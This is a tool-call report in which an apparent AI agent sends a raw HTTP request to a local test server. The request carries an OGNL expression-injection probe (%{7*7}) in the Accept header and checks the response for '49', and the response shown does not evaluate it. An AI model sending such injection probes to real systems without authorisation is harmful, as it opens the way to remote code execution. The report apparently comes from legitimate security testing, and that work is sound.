# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: accept_header_ognl
- **Call ID**: 3KdHT8dmq9SPrsogbiCi2bVA57O

## Parameters

Parameter generation took **9.46s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "accept_header_ognl",
  "params": {
    "https": "no",
    "keyword": "49",
    "method": "GET",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10
  }
}
```

<|TOOL_PARAM_packet_QhM1X|>
POST /sendMessageAction.action HTTP/1.1
Host: 127.0.0.1:32819
Content-Type: application/x-www-form-urlencoded
Accept: %{7*7}
Content-Length: 12

message=test
<|TOOL_PARAM_packet_END_QhM1X|>
``````````

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: "49"
method: GET
packet: |-
    POST /sendMessageAction.action HTTP/1.1
    Host: 127.0.0.1:32819
    Content-Type: application/x-www-form-urlencoded
    Accept: %{7*7}
    Content-Length: 12

    message=test
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32819/sendMessageAction.action (https=false)
[info] request packet (163 bytes):
POST /sendMessageAction.action HTTP/1.1
Host: 127.0.0.1:32819
Content-Type: application/x-www-form-urlencoded
Accept: %{7*7}
Content-Length: 12

message=test
[info] remote 127.0.0.1:32819 is open
[info] dns: 166ns, connect: 259.41µs, server: 4.168466ms, total: 5.056431ms
[info] response: HTTP/1.1 200 (body size: 1040)
[info] request packet [size:163] saved to /home/djx/yakit-projects/temp/http-request-1176161932.txt
[info] response packet [size:1257] saved to /home/djx/yakit-projects/temp/http-response-499326508.txt
[info] response packet (1257 bytes):
HTTP/1.1 200
Set-Cookie: JSESSIONID=4B0667224F531A983B3C515EA755A2CB; Path=/; HttpOnly
Content-Type: text/html; charset=ISO-8859-1
Content-Language: en
Date: Wed, 09 Dec 2026 08:35:45 GMT
Content-Length: 1040


<!DOCTYPE html>
<html>
<head>
    <title>Success</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #f4f4f4;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }
        .container {
            background-color: white;
            padding: 20px;
            border-radius: 10px;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.1);
            width: 400px;
        }
        h1 {
            color: #333;
            text-align: center;
        }
        h2 {
            color: #555;
        }
        p {
            color: #666;
            background-color: #e9ecef;
            padding: 10px;
            border-radius: 5px;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>Message registered successfully.</h1>
        
            <h2>Your message:</h2>
            <p>test</p>
        
    </div>
</body>
</html>


[info] searching keyword pattern: 49
``````````

## STDERR

(empty)
